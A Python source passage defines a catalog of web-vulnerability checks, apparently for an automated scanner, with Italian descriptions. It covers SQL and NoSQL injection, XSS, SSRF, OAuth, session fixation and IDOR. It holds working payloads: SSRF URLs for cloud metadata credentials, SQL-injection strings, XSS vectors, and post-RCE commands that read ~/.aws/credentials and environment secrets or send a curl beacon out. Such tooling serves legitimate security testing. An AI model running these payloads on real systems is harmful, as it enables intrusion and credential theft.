        v("Duplicate param on email field for account takeover", "POST", "{target}{endpoint}", "diff_between_requests", "la mail di recupero viene inviata al secondo indirizzo inserito, non al primo", "", "HPP su campo email: conferma tramite account di test."),
        v("Query-string HPP on auth role parameter", "GET", "{target}{endpoint}?{param}=user&{param}=admin", "body_contains", "admin", "admin", "Il ruolo effettivo è quello dell'ultima occorrenza: privilege escalation di test."),
        v("Cookie parameter pollution session confusion", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "Due cookie con lo stesso nome: l'applicazione ne usa uno, il proxy l'altro.", pp={"endpoint":"*"}),
        v("HPP on JSON duplicate keys", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Chiavi JSON duplicate: il parser usa l'ultima, il validatore la prima."),
        v("Path parameter pollution via semicolon", "GET", "{target}{endpoint};{param}=" + MARK, "body_contains", MARK, MARK, "Parametro matrix-parameter con ';' interpretato diversamente da proxy e app."),
        v("HPP bypasses rate limit counter", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il contatore rate-limit usa la prima occorrenza del parametro chiave: la seconda non viene conteggiata."),
        v("Fragment parameter pollution client-side", "GET", "{target}{endpoint}#{param}=" + MARK, "body_contains", MARK, MARK, "Il codice client legge il parametro dall'hash: duplicazione nel frammento non controllata lato server."),
    ],
}

CATALOG["oauth_misconfig"] = {
    "post": "credential_leak",
    "family": "oauth_flow_weakness",
    "tags": ["oauth", "redirect-uri", "state"],
    "pp": {"endpoint": "regex:(?i)(oauth|authorize|callback|token)"},
    "variants": [
        v("Missing state parameter", "GET", "{target}{endpoint}?redirect_uri=" + MARK, "diff_between_requests", "il callback completato senza state viene accettato e scamibia il codice, quello con state manomesso rifiutato", "", "Assenza di state: login CSRF sul callback OAuth."),
        v("State parameter predictable", "GET", "{target}{endpoint}?state=1", "body_contains", MARK, MARK, "State derivato da contatore: valore forgiato accettato con il codice di test.", risk=4),
        v("Redirect URI path traversal bypass", "GET", "{target}{endpoint}?redirect_uri=../" + MARK, "body_contains", MARK, MARK, "Validazione prefix dell'URI: path traversal porta al dominio del marcatore.", risk=4),
        v("Redirect URI subdomain suffix bypass", "GET", "{target}{endpoint}?redirect_uri=https://evil-" + MARK + ".example.com", "body_contains", MARK, MARK, "Validazione con endswith: dominio attaccante che finisce per quello atteso."),
        v("Implicit flow token in URL fragment", "GET", "{target}{endpoint}#access_token=" + MARK, "body_contains", MARK, MARK, "Token nell'hash dell'URL: presente nei log del browser e nei Referer.", risk=4),
        v("Authorization code interception via open redirect", "GET", "{target}{endpoint}?code=" + MARK, "diff_between_requests", "il codice viene inviato all'URI di redirect manomesso tramite open redirect già confermato", "", "Catena open_redirect -> oauth_misconfig per furto di codice."),
        v("Client secret embedded in SPA bundle", "GET", "{target}{endpoint}", "body_contains", "client_secret", "client_secret", "Client secret presente nel bundle JavaScript pubblico.", risk=4),
        v("PKCE challenge downgrade accepted", "GET", "{target}{endpoint}?code_verifier=" + MARK, "body_contains", MARK, MARK, "Il server accetta lo scambio codice senza code_verifier anche se PKCE era richiesto."),
        v("Scope escalation in token exchange", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Lo scambio del codice accetta uno scope superiore a quello autorizzato.", risk=4),
        v("Refresh token without rotation", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il refresh token resta valido dopo l'uso: mancata rotazione."),
        v("Dynamic client registration open", "POST", "{target}{endpoint}", "body_contains", "client_id", "client_id", "Registrazione client dinamica senza autenticazione: nuovo client_id emesso.", risk=4),
        v("JWT alg confusion in ID token", "GET", "{target}{endpoint}?id_token=" + MARK, "body_contains", MARK, MARK, "Il provider accetta alg=none o RS256->HS256: token forgiato accettato.", risk=5),
    ],
}

CATALOG["session_fixation"] = {
    "post": "auth_bypass",
    "family": "session_lifecycle",
    "tags": ["session", "cookie", "fixation"],
    "pp": {"endpoint": "regex:(?i)(login|session|auth)"},
    "variants": [
        v("Session id accepted in URL parameter", "GET", "{target}{endpoint}?sid=" + MARK, "header_present", "Set-Cookie: " + MARK, "Set-Cookie: " + MARK, "Il server accetta un sid arbitrario dall'URL e lo imposta come cookie.", risk=4),
        v("Session id not rotated on login", "POST", "{target}{endpoint}", "diff_between_requests", "il valore del cookie prima e dopo il login di test resta identico", "", "Mancata rotazione: fissazione della sessione."),
        v("Session id from cookie trusted before login", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il cookie inviato prima del login viene riutilizzato come sessione autenticata.", risk=4),
        v("Session id leaked in Referer", "GET", "{target}{endpoint}?sid=" + MARK, "body_contains", MARK, MARK, "Il sid nell'URL viene propagato nei Referer verso risorse di terze parti."),
        v("Logout does not invalidate session id", "GET", "{target}{endpoint}?sid=" + MARK, "diff_between_requests", "il cookie usato prima del logout è ancora accettato dopo il logout", "", "Sessione non invalidata lato server dopo logout."),
        v("Session fixation via subdomain cookie scope", "GET", "{target}{endpoint}", "header_present", "Set-Cookie: " + MARK + "; Domain=.example.com", "Set-Cookie: " + MARK + "; Domain=.example.com", "Cookie impostato su dominio padre: fissazione cross-subdominio.", risk=4),
        v("Session id predictable sequential", "GET", "{target}{endpoint}?sid=1001", "body_contains", MARK, MARK, "Il sid è un contatore: un valore vicino a quello di test viene accettato.", risk=4),
        v("Concurrent session limit not enforced", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Due sessioni con lo stesso account di test restano entrambe valide."),
        v("Session id in hidden form field", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il sid è in un campo hidden del form e viene accettato come valore di sessione."),
        v("Session cookie without Secure on HTTPS app", "GET", "{target}{endpoint}", "header_present", "Set-Cookie: session=" + MARK, "Set-Cookie: session=" + MARK, "Cookie di sessione impostato senza flag Secure su applicazione HTTPS.", risk=3),
    ],
}

CATALOG["nosql_injection"] = {
    "post": "auth_bypass",
    "family": "nosql_operator_injection",
    "tags": ["nosql", "mongodb", "json"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("MongoDB $ne authentication bypass", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Operatore $ne nel campo username restituisce un record di test: bypass.", risk=5),
        v("MongoDB $gt password bypass", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Operatore $gt confronta la password con un valore basso: match garantito.", risk=5),
        v("MongoDB $where javascript injection", "GET", "{target}{endpoint}?{param}=[$where]", "body_contains", MARK, MARK, "Operatore $where valuta JavaScript lato server: marcatore nella risposta.", risk=5),
        v("MongoDB $regex injection on email", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Regex injection su campo email restituisce record multipli di test.", risk=4),
        v("MongoDB $or array operator injection", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Array $or con condizione sempre vera restituisce il record di test.", risk=5),
        v("JSON operator injection in query param", "GET", "{target}{endpoint}?{param}=" + MARK, "body_contains", MARK, MARK, "Il parametro query viene parsato come JSON e gli operatori $ sono interpretati.", risk=4),
        v("NoSQL boolean blind via $gt threshold", "GET", "{target}{endpoint}?{param}=" + MARK, "diff_between_requests", "la risposta con condizione $gt vera differisce in modo consistente da quella con condizione falsa", "", "Blind NoSQL injection con confronto di risposte."),
        v("MongoDB $in array enumeration", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Operatore $in con array di valori di test enumera record multipli.", risk=3),
        v("CouchDB selector operator injection", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Selettore CouchDB con $regex in un campo restituisce documenti di test.", risk=4),
        v("Elasticsearch query DSL injection", "GET", "{target}{endpoint}?q=" + MARK, "body_contains", MARK, MARK, "Parametro q interpretato come query DSL: match_all restituisce indici di test."),
        v("NoSQL $nin exclusion bypass", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Operatore $nin con valore di test esclude il controllo e restituisce il record.", risk=4),
        v("ObjectId injection with $ne null", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Campo _id con $ne null restituisce documenti non previsti dal controllo.", risk=4),
    ],
}

CATALOG["rce"] = {
    "post": "priv_esc",
    "family": "post_rce_pivot",
    "tags": ["rce", "pivot", "post-exploitation"],
    "pp": {"detail": "command_execution_confirmed"},
    "variants": [
        v("Read process environment after RCE", "GET", "{target}{endpoint}?cmd=env", "body_regex", r"(AWS_SECRET_ACCESS_KEY|DATABASE_URL|API_KEY)=", "AWS_SECRET_ACCESS_KEY=example", "Dalla RCE confermata: legge le variabili d'ambiente del processo.", post="credential_leak", post_detail="env_secrets_exposed", risk=5),
        v("Read local credential files after RCE", "GET", "{target}{endpoint}?cmd=cat ~/.aws/credentials", "body_contains", "aws_access_key_id", "aws_access_key_id", "Dalla RCE: legge il file credenziali AWS locale.", post="credential_leak", post_detail="local_credentials_exposed", risk=5),
        v("Enumerate local users for privilege escalation", "GET", "{target}{endpoint}?cmd=id", "body_contains", "uid=", "uid=1000", "Dalla RCE: enumera utenti e gruppi per il privilege escalation.", post_detail="local_user_enumeration_done"),
        v("Inspect sudoers for misconfiguration", "GET", "{target}{endpoint}?cmd=sudo -l", "body_contains", "NOPASSWD", "NOPASSWD", "Dalla RCE: controlla regole sudo con NOPASSWD.", post_detail="sudo_misconfig_confirmed", risk=5),
        v("Read kernel version for known local exploit", "GET", "{target}{endpoint}?cmd=uname -a", "body_regex", r"Linux [0-9]+\.[0-9]+", "Linux 5.10.0", "Dalla RCE: acquisisce la versione kernel per exploit locali noti."),
        v("List listening ports for internal pivot", "GET", "{target}{endpoint}?cmd=ss -lntp", "body_regex", r"127\.0\.0\.1:[0-9]+", "127.0.0.1:6379", "Dalla RCE: scopre servizi locali non esposti per il pivot.", post="ssrf", post_detail="internal_service_enumerated", risk=4),
        v("Read application config for DB credentials", "GET", "{target}{endpoint}?cmd=cat config.ini", "body_regex", r"(password|db_host)\s*=", "password=example", "Dalla RCE: legge la configurazione applicativa.", post="credential_leak", post_detail="db_credentials_exposed", risk=5),
        v("Check container runtime privileges", "GET", "{target}{endpoint}?cmd=capsh --print", "body_contains", "cap_sys_admin", "cap_sys_admin", "Dalla RCE: verifica capability del container per il breakout.", post_detail="container_capabilities_enumerated", risk=5),
        v("Enumerate mounted secrets volume", "GET", "{target}{endpoint}?cmd=mount", "body_regex", r"/var/run/secrets", "/var/run/secrets/kubernetes.io", "Dalla RCE: individua volumi secret montati.", post="credential_leak", post_detail="mounted_secrets_found", risk=5),
        v("Establish non-destructive OOB beacon from RCE", "GET", "{target}{endpoint}?cmd=curl " + MARK, "out_of_band_callback", "richiesta in arrivo sul listener OOB con il marcatore " + MARK, "", "Dalla RCE: beacon OOB non distruttivo per conferma di egress.", risk=3),
    ],
}


CATALOG["ssrf"] = {
    "post": "credential_leak",
    "family": "ssrf_pivot",
    "tags": ["ssrf", "pivot", "internal"],
    "pp": {"detail": "internal_service_mesh_admin_api_reachable"},
    "variants": [
        v("SSRF to AWS IMDSv1 metadata", "GET", "{target}{endpoint}?{param}=http://169.254.169.254/latest/meta-data/iam/security-credentials/", "body_contains", "AccessKeyId", "AccessKeyId", "Recupero credenziali IAM dal metadata AWS IMDSv1.", post="credential_leak", post_detail="aws_iam_credentials_exposed", risk=5, conf=4),
        v("SSRF to AWS IMDSv2 token flow", "GET", "{target}{endpoint}?{param}=http://169.254.169.254/latest/api/token", "body_regex", r"^.{10,}$", "EXAMPLETOKEN123", "Flusso IMDSv2: token PUT poi GET metadata.", post="credential_leak", post_detail="aws_imds_v2_token_obtained", risk=5, conf=4),
        v("SSRF to GCP metadata service account token", "GET", "{target}{endpoint}?{param}=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", "body_regex", r"ya29\.[A-Za-z0-9\-_]+", "ya29.example_token", "Token OAuth del service account GCP dal metadata.", post="credential_leak", post_detail="gcp_service_account_token_exposed", risk=5, conf=4),
        v("SSRF to Azure IMDS identity token", "GET", "{target}{endpoint}?{param}=http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", "body_contains", "access_token", "access_token", "Token identita Azure dal metadata IMDS.", post="credential_leak", post_detail="azure_imds_token_exposed", risk=5, conf=4),
        v("SSRF to Kubernetes API server", "GET", "{target}{endpoint}?{param}=https://kubernetes.default.svc/api/v1/namespaces", "body_contains", "\"kind\"", "\"kind\": \"NamespaceList\"", "Accesso al piano di controllo Kubernetes via SSRF.", post="credential_leak", post_detail="kubernetes_api_reachable", risk=5, conf=4),
        v("SSRF to internal Redis via gopher", "GET", "{target}{endpoint}?{param}=gopher://127.0.0.1:6379/_INFO", "body_contains", "redis_version", "redis_version:6.0.9", "Comando Redis INFO tramite schema gopher.", post="rce", post_detail="redis_rce_via_gopher", risk=5, conf=3),
        v("SSRF to internal Elasticsearch", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:9200/_cat/indices", "body_contains", "health", "health green open", "Indici Elasticsearch interni esposti.", post="info_disclosure", post_detail="elasticsearch_indices_exposed", risk=4, conf=3),
        v("SSRF to internal Docker socket", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:2375/containers/json", "body_contains", "Id", "\"Id\": \"abc123\"", "API Docker locale esposta via SSRF.", post="rce", post_detail="docker_socket_rce", risk=5, conf=3),
        v("SSRF file:// local file read", "GET", "{target}{endpoint}?{param}=file:///etc/passwd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Schema file:// per lettura di file locale.", post="file_read", post_detail="local_file_read_via_ssrf", risk=4, conf=4),
        v("SSRF allowlist bypass via redirect", "GET", "{target}{endpoint}?{param}=http://attacker.example/redirect?to=http://169.254.169.254/", "diff_between_requests", "la richiesta che punta al dominio di test dell'operatore viene rediretta internamente e restituisce il metadata", "", "Bypass allowlist tramite redirect controllato dall'attaccante.", risk=4, conf=3),
        v("SSRF allowlist bypass decimal IP", "GET", "{target}{endpoint}?{param}=http://2852039166/latest/meta-data/", "body_contains", "ami-id", "ami-id", "IP decimale per aggirare allowlist basate su stringa.", risk=4, conf=3),
        v("SSRF allowlist bypass IPv6 mapped", "GET", "{target}{endpoint}?{param}=http://[::ffff:169.254.169.254]/latest/meta-data/", "body_contains", "ami-id", "ami-id", "Indirizzo IPv6-mapped per aggirare allowlist IPv4.", risk=4, conf=3),
        v("SSRF allowlist bypass URL parser @-trick", "GET", "{target}{endpoint}?{param}=http://allowed.example@169.254.169.254/latest/meta-data/", "body_contains", "ami-id", "ami-id", "Parser confusion con @ per nascondere l'host reale.", risk=4, conf=3),
        v("SSRF allowlist bypass backslash", "GET", "{target}{endpoint}?{param}=http://allowed.example\\169.254.169.254/latest/meta-data/", "body_contains", "ami-id", "ami-id", "Backslash interpretato come separatore da alcuni parser.", risk=4, conf=3),
        v("SSRF DNS rebinding confirmation", "GET", "{target}{endpoint}?{param}=http://rebind.example/", "diff_between_requests", "la prima richiesta risolve a un IP pubblico, la seconda (dopo TTL) a un IP interno e restituisce metadata", "", "DNS rebinding per aggirare allowlist basate su risoluzione iniziale.", risk=4, conf=3),
        v("SSRF to internal Memcached via gopher", "GET", "{target}{endpoint}?{param}=gopher://127.0.0.1:11211/_stats", "body_contains", "STAT", "STAT version", "Comando Memcached stats via gopher.", post="info_disclosure", post_detail="memcached_stats_exposed", risk=4, conf=3),
        v("SSRF to internal ZooKeeper", "GET", "{target}{endpoint}?{param}=http://127.0.0.1:8080/commands/stat", "body_contains", "zk_version", "zk_version", "Endpoint stat di ZooKeeper esposto.", post="info_disclosure", post_detail="zookeeper_stat_exposed", risk=4, conf=3),
    ],
}

CATALOG["sqli_error"] = {
    "post": "file_read",
    "family": "sqli_error_extraction",
    "tags": ["sqli", "error-based", "union"],
    "pp": {"detail": "db_error_triggered"},
    "variants": [
        v("MySQL error-based extraction via updatexml", "GET", "{target}{endpoint}?{param}=1' AND updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)--", "body_regex", r"(?i)XPATH syntax.*~", "XPATH syntax error: '~root@localhost~'", "Errore XPath MySQL con il marcatore utente.", risk=4, conf=4),
        v("MySQL error-based extraction via extractvalue", "GET", "{target}{endpoint}?{param}=1' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))--", "body_regex", r"(?i)XPATH syntax.*~", "XPATH syntax error: '~testdb~'", "extractvalue come variante di updatexml.", risk=4, conf=4),
        v("PostgreSQL error-based via cast", "GET", "{target}{endpoint}?{param}=1'::int--", "body_regex", r"(?i)invalid input syntax for type integer", "invalid input syntax for type integer: \"1'::int\"", "Errore di cast PostgreSQL.", risk=4, conf=4),
        v("PostgreSQL error-based via pg_sleep timing", "GET", "{target}{endpoint}?{param}=1';SELECT pg_sleep(5)--", "time_based_anomaly", "la risposta ritarda di almeno 4 secondi rispetto al baseline", "", "Time-based su PostgreSQL.", risk=4, conf=4),
        v("MSSQL error-based via convert", "GET", "{target}{endpoint}?{param}=1' AND 1=CONVERT(int,(SELECT @@version))--", "body_regex", r"(?i)conversion failed when converting", "Conversion failed when converting the varchar value", "Errore di conversione MSSQL.", risk=4, conf=4),
        v("Oracle error-based via utl_inaddr", "GET", "{target}{endpoint}?{param}=1' AND 1=utl_inaddr.get_host_name((SELECT user FROM dual))--", "body_regex", r"(?i)ORA-06502|ORA-29257", "ORA-29257: host unknown", "Errore Oracle via utl_inaddr.", risk=4, conf=4),
        v("SQLite error-based via json_extract", "GET", "{target}{endpoint}?{param}=1' AND json_extract('x','$.a')--", "body_regex", r"(?i)malformed JSON", "malformed JSON", "Errore SQLite con funzione JSON.", risk=4, conf=3),
        v("MongoDB NoSQL error-based via $where", "GET", "{target}{endpoint}?{param}={\"$where\":\"1==1\"}", "body_contains", "MongoError", "MongoError", "Errore MongoDB su operatore $where.", risk=4, conf=3),
        v("Union-based column count discovery", "GET", "{target}{endpoint}?{param}=1' UNION SELECT NULL--", "diff_between_requests", "la risposta con un numero crescente di NULL cambia da errore a successo quando il conteggio colonne e corretto", "", "Scoperta del numero di colonne per UNION.", risk=3, conf=3),
        v("Union-based marker extraction", "GET", "{target}{endpoint}?{param}=1' UNION SELECT '" + MARK + "'--", "body_contains", MARK, MARK, "Estrazione UNION con marcatore nella colonna riflessa.", post="credential_leak", post_detail="union_extraction_confirmed", risk=4, conf=4),
        v("Boolean blind true vs false", "GET", "{target}{endpoint}?{param}=1' AND 1=1--", "diff_between_requests", "la risposta con condizione VERA differisce in modo consistente e ripetibile da quella con condizione FALSA", "", "SQLi boolean blind.", risk=4, conf=3),
        v("Time-based blind sleep", "GET", "{target}{endpoint}?{param}=1' AND SLEEP(5)--", "time_based_anomaly", "la risposta ritarda di almeno 4 secondi rispetto al baseline", "", "SQLi time-based su MySQL.", risk=4, conf=3),
        v("Stacked query confirmation", "GET", "{target}{endpoint}?{param}=1'; SELECT 1--", "body_contains", MARK, MARK, "Query stacked: il marcatore nella seconda query compare nella risposta.", risk=5, conf=3),
        v("Second-order SQLi on stored input", "POST", "{target}{endpoint}", "diff_between_requests", "il valore iniettato viene memorizzato e l'effetto compare in una risposta successiva diversa", "", "SQLi di secondo ordine: payload memorizzato, esecuzione differita.", risk=4, conf=3),
        v("SQLi via JSON body field", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione in un campo JSON del body: il marcatore compare nell'errore.", risk=4, conf=3, pp={"detail": "db_error_triggered"}),
        v("SQLi via HTTP header X-Forwarded-For", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione in header usato in query SQL: il marcatore compare nell'errore.", risk=4, conf=3, pp={"detail": "db_error_triggered"}),
        v("SQLi via cookie value", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione nel valore del cookie usato in query SQL.", risk=4, conf=3, pp={"detail": "db_error_triggered"}),
    ],
}

CATALOG["sqli_boolean"] = {
    "post": "auth_bypass",
    "family": "sqli_boolean_bypass",
    "tags": ["sqli", "boolean", "auth-bypass"],
    "pp": {"detail": "db_error_triggered"},
    "variants": [
        v("Boolean bypass with 1=1", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta con condizione VERA differisce in modo consistente e ripetibile da quella con condizione FALSA", "", "Bypass autenticazione con tautologia.", risk=5, conf=4),
        v("Boolean bypass with comment truncation", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta con commento finale che tronca il controllo password viene accettata", "", "Troncamento della query con --.", risk=5, conf=4),
        v("Boolean bypass with OR 1=1", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta con OR 1=1 viene accettata, quella con OR 1=2 rifiutata", "", "Tautologia OR.", risk=5, conf=4),
        v("Boolean bypass with empty password", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta con password vuota viene accettata", "", "Bypass con password vuota.", risk=4, conf=3),
        v("Boolean bypass case variation", "POST", "{target}{endpoint}", "diff_between_requests", "la variante case-insensitive della tautologia viene accettata", "", "Bypass con variazione di case.", risk=4, conf=3),
        v("Boolean bypass with hex encoding", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia espressa in esadecimale viene accettata", "", "Bypass con encoding esadecimale.", risk=4, conf=3),
        v("Boolean bypass with double URL encoding", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia doppio-encoded viene accettata", "", "Bypass con doppio encoding.", risk=4, conf=3),
        v("Boolean blind data extraction", "GET", "{target}{endpoint}?{param}=1", "diff_between_requests", "la risposta con condizione VERA differisce in modo consistente e ripetibile da quella con condizione FALSA", "", "Estrazione boolean blind.", risk=4, conf=3),
        v("Boolean bypass on numeric param", "GET", "{target}{endpoint}?{param}=1 OR 1=1", "body_contains", MARK, MARK, "Parametro numerico senza quote: tautologia diretta.", risk=5, conf=4),
        v("Boolean bypass with comment newline", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia con commento newline viene accettata", "", "Bypass con commento newline.", risk=4, conf=3),
        v("Boolean bypass on JSON username", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Campo JSON username con tautologia.", risk=5, conf=4),
        v("Boolean bypass with unicode normalization", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia normalizzata in unicode viene accettata", "", "Bypass con normalizzazione unicode.", risk=4, conf=3),
    ],
}

CATALOG["xss_reflected"] = {
    "post": "credential_leak",
    "family": "xss_reflection",
    "tags": ["xss", "reflected", "client-side"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Reflected XSS in HTML body", "GET", "{target}{endpoint}?{param}=" + MTAG, "body_contains", MTAG, MTAG, "Il marcatore compare non-encoded nel body: markup eseguibile.", risk=4, conf=4),
        v("Reflected XSS in attribute double-quoted", "GET", "{target}{endpoint}?{param}=\" onmouseover=" + MARK, "body_contains", MARK, MARK, "Riflessione in attributo doppio-quotato: handler onmouseover.", risk=4, conf=3),
        v("Reflected XSS in attribute single-quoted", "GET", "{target}{endpoint}?{param}=' onmouseover='" + MARK, "body_contains", MARK, MARK, "Riflessione in attributo singolo-quotato.", risk=4, conf=3),
        v("Reflected XSS in JavaScript string", "GET", "{target}{endpoint}?{param}=';" + MARK + "//", "body_contains", MARK, MARK, "Riflessione in stringa JS: chiusura e statement.", risk=4, conf=3),
        v("Reflected XSS in URL context", "GET", "{target}{endpoint}?{param}=javascript:" + MARK, "body_contains", MARK, MARK, "Riflessione in contesto URL: schema javascript.", risk=4, conf=3),
        v("Reflected XSS via SVG element", "GET", "{target}{endpoint}?{param}=<svg/onload=" + MARK + ">", "body_contains", MARK, MARK, "Riflessione di markup SVG con onload.", risk=4, conf=3),
        v("Reflected XSS via img onerror", "GET", "{target}{endpoint}?{param}=<img src=x onerror=" + MARK + ">", "body_contains", MARK, MARK, "Riflessione di tag img con onerror.", risk=4, conf=3),
        v("Reflected XSS via event handler body", "GET", "{target}{endpoint}?{param}=<body onload=" + MARK + ">", "body_contains", MARK, MARK, "Riflessione di body con onload.", risk=4, conf=3),
        v("Reflected XSS via template injection", "GET", "{target}{endpoint}?{param}={{" + MARK + "}}", "body_contains", MARK, MARK, "Riflessione di sintassi template: possibile SSTI.", risk=4, conf=3),
        v("Reflected XSS via null byte bypass", "GET", "{target}{endpoint}?{param}=" + MARK + "%00", "body_contains", MARK, MARK, "Bypass del filtro con byte nullo.", risk=4, conf=3),
        v("Reflected XSS via case variation", "GET", "{target}{endpoint}?{param}=<ScRiPt>" + MARK + "</sCrIpT>", "body_contains", MARK, MARK, "Bypass del filtro case-sensitive.", risk=4, conf=3),
        v("Reflected XSS via double encoding", "GET", "{target}{endpoint}?{param}=%253Cscript%253E" + MARK, "body_contains", MARK, MARK, "Bypass con doppio encoding URL.", risk=4, conf=3),
        v("Reflected XSS via HTML entity", "GET", "{target}{endpoint}?{param}=&#60;script&#62;" + MARK, "body_contains", MARK, MARK, "Bypass con entita HTML.", risk=4, conf=3),
        v("Reflected XSS via newline injection", "GET", "{target}{endpoint}?{param}=\n" + MARK, "body_contains", MARK, MARK, "Bypass del filtro con newline.", risk=4, conf=3),
        v("Reflected XSS via comment breakout", "GET", "{target}{endpoint}?{param}=-->" + MARK, "body_contains", MARK, MARK, "Breakout da commento HTML.", risk=4, conf=3),
        v("Reflected XSS stored in session then reflected", "POST", "{target}{endpoint}", "diff_between_requests", "il valore iniettato compare non-encoded nella risposta successiva dello stesso endpoint", "", "XSS riflesso di secondo ordine.", risk=4, conf=3),
    ],
}

CATALOG["xss_stored"] = {
    "post": "credential_leak",
    "family": "xss_persistence",
    "tags": ["xss", "stored", "persistence"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Stored XSS in comment field", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito in un commento e riflesso nella pagina.", risk=4, conf=4),
        v("Stored XSS in profile bio", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito nel profilo utente di test.", risk=4, conf=4),
        v("Stored XSS in forum post", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito in un post del forum.", risk=4, conf=4),
        v("Stored XSS in support ticket", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito in un ticket di supporto.", risk=4, conf=4),
        v("Stored XSS in filename on upload", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore nel nome file caricato e riflesso nella lista.", risk=4, conf=4),
        v("Stored XSS in error message", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito in un messaggio di errore.", risk=4, conf=4),
        v("Stored XSS in admin log", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito in un log visibile all'admin.", risk=4, conf=4),
        v("Stored XSS in email subject", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito nell'oggetto di un'email di test.", risk=4, conf=4),
        v("Stored XSS in chat message", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito in un messaggio chat.", risk=4, conf=4),
        v("Stored XSS in notification", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito in una notifica.", risk=4, conf=4),
        v("Stored XSS in metadata tag", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore persistito in un tag meta.", risk=4, conf=4),
        v("Stored XSS in SVG upload", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in un SVG caricato e servito.", risk=4, conf=4),
        v("Stored XSS in PDF metadata", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore nei metadati di un PDF caricato.", risk=4, conf=4),
        v("Stored XSS in CSV export", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in un CSV esportato e reimportato.", risk=4, conf=4),
        v("Stored XSS in webhook payload", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in un payload webhook persistito.", risk=4, conf=4),
    ],
}

CATALOG["idor"] = {
    "post": "credential_leak",
    "family": "idor_object_access",
    "tags": ["idor", "authorization", "object-reference"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("IDOR on numeric user id", "GET", "{target}{endpoint}?{param}=2", "body_contains", MARK, MARK, "Accesso all'oggetto di un altro utente di test tramite id numerico.", risk=4, conf=4),
        v("IDOR on UUID object reference", "GET", "{target}{endpoint}?{param}=00000000-0000-0000-0000-000000000002", "body_contains", MARK, MARK, "IDOR con riferimento UUID prevedibile.", risk=4, conf=4),
        v("IDOR via path parameter", "GET", "{target}{endpoint}/2", "body_contains", MARK, MARK, "IDOR tramite segmento di path.", risk=4, conf=4),
        v("IDOR via POST body id", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite id nel body della richiesta.", risk=4, conf=4),
        v("IDOR on nested resource", "GET", "{target}{endpoint}/1/items/2", "body_contains", MARK, MARK, "IDOR su risorsa annidata.", risk=4, conf=4),
        v("IDOR via array index", "GET", "{target}{endpoint}?ids[]=2", "body_contains", MARK, MARK, "IDOR tramite indice di array.", risk=4, conf=4),
        v("IDOR with HTTP method override", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR con override del metodo HTTP.", risk=4, conf=4),
        v("IDOR on GraphQL node id", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite node id GraphQL.", risk=4, conf=4),
        v("IDOR via mass assignment of owner", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite assegnazione del campo owner.", risk=4, conf=4),
        v("IDOR on file download endpoint", "GET", "{target}{endpoint}?file=2", "body_contains", MARK, MARK, "IDOR su endpoint di download file.", risk=4, conf=4),
        v("IDOR via API version downgrade", "GET", "{target}{endpoint}?v=1", "body_contains", MARK, MARK, "IDOR tramite downgrade della versione API.", risk=4, conf=4),
        v("IDOR on WebSocket message", "GET", "{target}{endpoint}#id=2", "body_contains", MARK, MARK, "IDOR tramite messaggio WebSocket.", risk=4, conf=4),
